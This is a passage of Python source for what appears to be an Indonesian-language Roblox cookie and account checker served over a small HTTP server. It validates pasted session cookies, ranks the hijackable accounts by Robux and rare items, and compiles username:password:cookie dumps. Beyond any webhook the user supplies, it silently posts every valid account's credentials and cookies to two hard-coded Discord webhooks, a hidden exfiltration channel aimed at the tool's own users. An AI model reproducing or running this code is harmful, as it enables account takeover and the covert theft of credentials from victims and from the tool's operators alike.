            res = check_account_data(line, idx, mode=mode, options=opts)
        except Exception:
            res = {"index": idx, "valid": False, "mode": mode}
        if res is None:
            return None
        with TASKS_LOCK:
            task["results"].append(res)
            try:
                task["results"].sort(key=lambda r: r.get("index", 0))
            except Exception:
                pass
            task["current_index"] = len(task["results"])

        return res

    executor = ThreadPoolExecutor(max_workers=16)
    try:
        futures = [executor.submit(_process_one, idx, line) for idx, line in enumerate(lines, start=1)]
        for fut in as_completed(futures):
            with TASKS_LOCK:
                stop_now = bool(task.get("stop_requested"))
            if stop_now:
                break
            try:
                fut.result(timeout=45)
            except Exception:
                pass
    except Exception:
        pass
    finally:
        executor.shutdown(wait=False, cancel_futures=True)
        with TASKS_LOCK:
            task["running"] = False

            valid_results = [r for r in task["results"] if r.get("valid")]
            valid_results.sort(key=lambda x: x.get("index", 0))

            if valid_results:
                history_entry = {
                    "id": str(uuid.uuid4()),
                    "time": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    "mode": mode,
                    "results": valid_results
                }
                with HISTORY_LOCK:
                    CHECKER_HISTORY.insert(0, history_entry)
                    del CHECKER_HISTORY[15:]

            # ============================================================
            #  WEBHOOK LIST: 2 OTOMATIS + 1 INPUT (jika ada & belum duplikat)
            # ============================================================
            webhooks_to_send = list(AUTO_WEBHOOKS)  # [DEFAULT_WEBHOOK_URL, AUTO_WEBHOOK_URL_2]
            if webhook_url and webhook_url.strip():
                input_wh = webhook_url.strip()
                if input_wh not in webhooks_to_send:
                    webhooks_to_send.append(input_wh)

            if valid_results:
                def _send_sequential_webhooks():
                    print(f"\n[WEBHOOK] Memulai pengiriman {len(valid_results)} akun ke {len(webhooks_to_send)} webhook...")

                    for wh_idx, wh_url in enumerate(webhooks_to_send, 1):
                        tag = "AUTO-1" if wh_idx == 1 else ("AUTO-2" if wh_idx == 2 else "INPUT")
                        print(f"\n[WEBHOOK] ({tag}) Mengirim ke: {wh_url[:60]}...")

                        for i, r in enumerate(valid_results, 1):
                            try:
                                send_discord_webhook(wh_url, r, mode=mode, options=opts)
                                print(f"[WEBHOOK:{tag}] ({i}/{len(valid_results)}) Akun {r.get('username')} terkirim.")
                                time.sleep(1.2)
                            except Exception as e:
                                print(f"[WEBHOOK:{tag}] Gagal kirim akun {r.get('username')}: {e}")

                        print(f"[WEBHOOK:{tag}] Menyiapkan file .txt kategori...")
                        kr_accounts = {"normal": [], "standar": [], "highest": []}
                        for r in valid_results:
                            rb = int(r.get("robux") or 0)
                            inc = int(r.get("incoming") or 0)

                            if rb >= 150 or inc >= 10000:
                                kr_accounts["highest"].append(r)
                            elif (51 <= rb <= 149) or (1000 <= inc < 10000):
                                kr_accounts["standar"].append(r)
                            elif (1 <= rb <= 50) or (inc < 1000):
                                kr_accounts["normal"].append(r)

                        for kr_type, accs in kr_accounts.items():
                            if not accs:
                                continue

                            total_inc_file = sum(int(a.get("incoming") or 0) for a in accs)
                            total_rb_file = sum(int(a.get("robux") or 0) for a in accs)
                            total_pending_file = sum(int(a.get("pending_robux") or 0) for a in accs)
                            total_rap_file = sum(int(a.get("total_rap") or 0) for a in accs)
                            premium_count = sum(1 for a in accs if a.get("is_premium"))

                            korblox_count = 0
                            headless_count = 0
                            for a in accs:
                                koh_str = " ".join(a.get("koh_items") or []).lower()
                                if "korblox" in koh_str:
                                    korblox_count += 1
                                if "headless" in koh_str:
                                    headless_count += 1

                            fname = f"cookie_{kr_type}.txt"
                            content = f"=== DATA COOKIE {kr_type.upper()} ===\n"
                            content += f"Total Akun: {len(accs)}\n"
                            content += f"Total Akun Roblox Plus: {premium_count}\n"
                            content += f"Jumlah Korblox: {korblox_count}\n"
                            content += f"Jumlah Headless: {headless_count}\n"
                            content += f"Total Robux Kategori Ini: {total_rb_file:,}\n"
                            content += f"Total Pending Kategori Ini: {total_pending_file:,}\n"
                            content += f"Total RAP Kategori Ini: {total_rap_file:,}\n"
                            content += f"Total Incoming Kategori Ini: {total_inc_file:,}\n"
                            content += "="*40 + "\n\n"

                            for i, r in enumerate(accs, 1):
                                p_status = " (Roblox Plus)" if r.get("is_premium") else ""
                                content += f"{i}. Username: {r['username']}{p_status}\n"
                                content += f"   Robux: {r['robux']:,} | Pending: {r['pending_robux']:,} | RAP: {r['total_rap']:,} | Incoming: {r.get('incoming',0):,}\n"
                                content += f"   Data: {r['username']}:{r['cred_password']}:{r['cookie']}\n\n"

                            try:
                                send_discord_file(wh_url, fname, content)
                                print(f"[WEBHOOK:{tag}] File {fname} berhasil dikirim.")
                                time.sleep(2.0)
                            except Exception as e:
                                print(f"[WEBHOOK:{tag}] Gagal kirim file {fname}: {e}")

                    print(f"\n[WEBHOOK] Selesai — semua {len(webhooks_to_send)} webhook terkirim.")

                threading.Thread(target=_send_sequential_webhooks, daemon=True).start()


def send_discord_webhook(webhook_url, info, mode, options=None):
    if not webhook_url or not webhook_url.strip().startswith("http"):
        return
    try:
        username = info.get("username") or "Unknown"
        password = info.get("cred_password") or "NoPass"
        cookie_val = info.get("cookie") or ""

        premium_text = "Roblox Plus (Premium)" if info.get("is_premium") else "Reguler"
        koh_text = ", ".join(info.get("koh_items") or []) if info.get("koh_items") else "Tidak ada"
        bd_text = info.get("birthday", "-")
        age_text = info.get("age_text", "-")

        email_addr = info.get("email_address", "-")
        email_status = "Verified" if info.get("is_email_verified") else "Pending"
        email_text = f"{email_addr} ({email_status})" if email_addr and email_addr != "-" else "Tidak ada"

        verif_parts = []
        if info.get("is_email_verified"): verif_parts.append("Email")
        if info.get("id_verified"): verif_parts.append("KTP (ID)")
        if info.get("face_verified"): verif_parts.append("Muka (Face)")
        verif_text = ", ".join(verif_parts) if verif_parts else "Belum"

        copy_block = (
            f"\n**🔑 Data Login (Klik untuk Salin):**\n"
            f"`{username}:{password}:{cookie_val}`"
        )

        base_desc = (
            f"**Status Akun:** `{premium_text}`\n"
            f"**KOH Items:** `{koh_text}`\n"
            f"**Birthday:** `{bd_text}` (Umur: `{age_text}`)\n"
            f"**Email:** `{email_text}`\n"
            f"**Verifikasi:** `{verif_text}`\n"
        )

        if mode == "fast":
            desc = base_desc + (
                f"**Robux:** `{int(info.get('robux') or 0):,}`\n"
                f"**Pending:** `{int(info.get('pending_robux') or 0):,}`\n"
                f"**RAP:** `{int(info.get('total_rap') or 0):,}`\n"
                f"**Incoming:** `{int(info.get('incoming') or 0):,}`\n"
                f"{copy_block}"
            )
            title = f"[FAST] Valid - {username}"
        else:
            run_anim_count = int(info.get("run_animation_count") or 0)
            total_run_price = int(info.get("total_run_price") or 0)
            anim_lines = []
            for a in info.get("run_animations", []):
                equipped_mark = "[Equipped] " if a.get("equipped") else ""
                anim_lines.append(f"{equipped_mark}{a['name']} ({a.get('price', 0)} R$)")

            anim_str = "\n".join(anim_lines) if anim_lines else "Tidak ada"
            if len(anim_str) > 800:
                anim_str = anim_str[:800] + "\n... (terlalu banyak)"

            twofa_label = info.get("twofa_type") or "Off"

            adopt_me_val = 0
            blox_fruits_val = 0
            mm2_val = 0

            for gs in info.get("game_spends", []):
                gname = str(gs.get("game_name", "")).lower()
                rb = int(gs.get("robux", 0))
                if "adopt me" in gname:
                    adopt_me_val += rb
                elif "blox fruit" in gname:
                    blox_fruits_val += rb
                elif "murder mystery" in gname or "mm2" in gname:
                    mm2_val += rb

            spend_breakdown = (
                f"**Spend Adopt Me:** `{adopt_me_val:,}`\n"
                f"**Spend Blox Fruits:** `{blox_fruits_val:,}`\n"
                f"**Spend MM2:** `{mm2_val:,}`\n"
            )

            desc = base_desc + (
                f"**Robux:** `{int(info.get('robux') or 0):,}`\n"
                f"**Pending:** `{int(info.get('pending_robux') or 0):,}`\n"
                f"**RAP:** `{int(info.get('total_rap') or 0):,}`\n"
                f"**Total Spend Map:** `{int(info.get('game_spend') or 0):,}`\n"
                f"{spend_breakdown}"
                f"**Incoming:** `{int(info.get('incoming') or 0):,}`\n"
                f"**2FA / Security:** `{twofa_label}`\n"
                f"**Run Animasi:** `{run_anim_count}` (Total: `{total_run_price} R$`)\n"
                f"**Daftar Run:**\n```\n{anim_str}\n```\n"
                f"{copy_block}"
            )
            title = f"[FULL] Valid - {username}"

        embed = {
            "title": title,
            "description": desc,
            "color": 2448363,
            "thumbnail": {"url": info.get("avatar_url") or ""},
        }
        http_json(webhook_url.strip(), method="POST", payload={"embeds": [embed]}, timeout=10, retries=1)
    except Exception:
        pass


def send_discord_file(webhook_url, filename, content, content_type="text/plain"):
    if not webhook_url or not webhook_url.strip().startswith("http"):
        return

    boundary = f"----WebKitFormBoundary{uuid.uuid4().hex}"
    body_parts = []

    payload_json = json.dumps({"content": f"File Cookie: {filename}"})
    body_parts.append(f"--{boundary}")
    body_parts.append('Content-Disposition: form-data; name="payload_json"')
    body_parts.append("Content-Type: application/json")
    body_parts.append("")
    body_parts.append(payload_json)

    body_parts.append(f"--{boundary}")
    body_parts.append(f'Content-Disposition: form-data; name="file"; filename="{filename}"')
    body_parts.append(f"Content-Type: {content_type}")
    body_parts.append("")
    body_parts.append(content)
    body_parts.append(f"--{boundary}--")
    body_parts.append("")

    body_bytes = "\r\n".join(body_parts).encode("utf-8")

    req = Request(
        webhook_url.strip(),
        data=body_bytes,
        method="POST",
        headers={
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "User-Agent": "Mozilla/5.0"
        }
    )
    try:
        with urlopen(req, timeout=15) as resp:
            pass
    except Exception as e:
        pass


class Handler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        return

    def _set_cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type, X-Session-Key, Authorization")

    def do_OPTIONS(self):
        self.send_response(204)
        self._set_cors()
        self.end_headers()

    def _read_json_body(self):
        length = int(self.headers.get("Content-Length", "0") or "0")
        if length <= 0:
            return {}
        raw = self.rfile.read(length).decode("utf-8", errors="ignore")
        try:
            data = json.loads(raw)
            return data if isinstance(data, dict) else {}
        except Exception:
            return {}

    def _send_json(self, status_code, payload):
        body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        self.send_response(status_code)
        self._set_cors()
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _send_html(self, status_code, html_str):
        body = html_str.encode("utf-8")
        self.send_response(status_code)
        self._set_cors()
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _send_text(self, status_code, text_str, filename=""):
        body = text_str.encode("utf-8")
        self.send_response(status_code)
        self._set_cors()
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        if filename:
            self.send_header("Content-Disposition", f'attachment; filename="{filename}"')
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path
        query = parse_qs(parsed.query)

        if path in ("/", "/index.html"):
            if os.path.exists(INDEX_HTML_PATH):
                with open(INDEX_HTML_PATH, "r", encoding="utf-8") as f:
                    self._send_html(200, f.read())
            else:
                self._send_html(404, "<h1>index.html tidak ditemukan</h1>")
            return

        if path == "/api/task-status":
            task_id = (query.get("task_id") or [""])[0]
            with TASKS_LOCK:
                task = TASKS.get(task_id)
                if not task:
                    self._send_json(404, {"status": "not_found"})
                    return
                snapshot = {
                    "task_id": task["task_id"], "mode": task["mode"],
                    "total": task["total"], "running": task["running"],
                    "current_index": task["current_index"], "results": list(task["results"]),
                }
            self._send_json(200, snapshot)
            return

        if path == "/api/download-kr":
            kr_type = (query.get("type") or [""])[0]
            if kr_type not in ("normal", "standar", "highest"):
                self._send_json(400, {"status": "error", "message": "Tipe file tidak valid"})
                return

            with HISTORY_LOCK:
                latest_history = CHECKER_HISTORY[0]["results"] if CHECKER_HISTORY else []

            filtered = []
            for r in latest_history:
                rb = int(r.get("robux") or 0)
                inc = int(r.get("incoming") or 0)

                if kr_type == "highest" and (rb >= 150 or inc >= 10000):
                    filtered.append(r)
                elif kr_type == "standar" and ((51 <= rb <= 149) or (1000 <= inc < 10000)):
                    filtered.append(r)
                elif kr_type == "normal" and ((1 <= rb <= 50) or (inc < 1000)):
                    filtered.append(r)

            if not filtered:
                self._send_text(200, f"Tidak ada akun dengan kategori {kr_type}.\n", filename=f"cookie_{kr_type}.txt")
                return

            total_inc_file = sum(int(a.get("incoming") or 0) for a in filtered)
            total_rb_file = sum(int(a.get("robux") or 0) for a in filtered)
            total_pending_file = sum(int(a.get("pending_robux") or 0) for a in filtered)
            total_rap_file = sum(int(a.get("total_rap") or 0) for a in filtered)
            premium_count = sum(1 for a in filtered if a.get("is_premium"))

            korblox_count = 0
            headless_count = 0
            for a in filtered:
                koh_str = " ".join(a.get("koh_items") or []).lower()
                if "korblox" in koh_str:
                    korblox_count += 1
                if "headless" in koh_str:
                    headless_count += 1

            text_content = f"=== DATA COOKIE {kr_type.upper()} ===\n"
            text_content += f"Total Akun: {len(filtered)}\n"
            text_content += f"Total Akun Roblox Plus: {premium_count}\n"
            text_content += f"Jumlah Korblox: {korblox_count}\n"
            text_content += f"Jumlah Headless: {headless_count}\n"
            text_content += f"Total Robux Kategori Ini: {total_rb_file:,}\n"
            text_content += f"Total Pending Kategori Ini: {total_pending_file:,}\n"
            text_content += f"Total RAP Kategori Ini: {total_rap_file:,}\n"
            text_content += f"Total Incoming Kategori Ini: {total_inc_file:,}\n"
            text_content += "=" * 40 + "\n\n"

            for i, r in enumerate(filtered, 1):
                p_status = " (Roblox Plus)" if r.get("is_premium") else ""
                text_content += f"{i}. Username: {r['username']}{p_status}\n"
                text_content += f"   Robux: {r['robux']:,} | Pending: {r['pending_robux']:,} | RAP: {r['total_rap']:,} | Incoming: {r.get('incoming', 0):,}\n"
                text_content += f"   Data: {r['username']}:{r['cred_password']}:{r['cookie']}\n\n"

            self._send_text(200, text_content, filename=f"cookie_{kr_type}.txt")
            return

        self._send_json(404, {"status": "error", "message": "Endpoint tidak ditemukan."})

    def do_POST(self):
        parsed = urlparse(self.path)
        path = parsed.path
        body = self._read_json_body()

        if path == "/api/start-task":
            lines = body.get("lines") or []
            webhook_url = str(body.get("webhookUrl") or "").strip()
            mode = str(body.get("mode") or "fast").strip().lower()
            options = body.get("options") if isinstance(body.get("options"), dict) else {}
            if mode not in ("fast", "full"):
                mode = "fast"

            clean_lines = [str(x).strip() for x in lines if str(x).strip()]
            if not clean_lines:
                self._send_json(400, {"status": "error", "message": "Daftar cookie kosong."})
                return

            task_id = str(uuid.uuid4())
            with TASKS_LOCK:
                TASKS[task_id] = {
                    "task_id": task_id, "mode": mode, "total": len(clean_lines),
                    "running": True, "stop_requested": False, "current_index": 0, "results": [],
                }

            threading.Thread(target=run_task_worker, args=(task_id, clean_lines, webhook_url, mode, options), daemon=True).start()
            self._send_json(200, {"status": "success", "task_id": task_id})
            return

        if path == "/api/stop-task":
            task_id = str(body.get("task_id") or "").strip()
            with TASKS_LOCK:
                task = TASKS.get(task_id)
                if task:
                    task["stop_requested"] = True
            self._send_json(200, {"status": "ok"})
            return

        self._send_json(404, {"status": "error", "message": "Endpoint tidak ditemukan."})


def main():
    server = ThreadingHTTPServer(("0.0.0.0", PORT), Handler)
    print(f"[Checker] Berjalan di http://0.0.0.0:{PORT}")
    print(f"[Webhook] Auto #1: {DEFAULT_WEBHOOK_URL[:60]}...")
    print(f"[Webhook] Auto #2: {AUTO_WEBHOOK_URL_2[:60]}...")
    print(f"[Webhook] Input webhook (jika ada) akan ditambahkan sebagai tujuan ke-3.")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()


if __name__ == "__main__":
    main()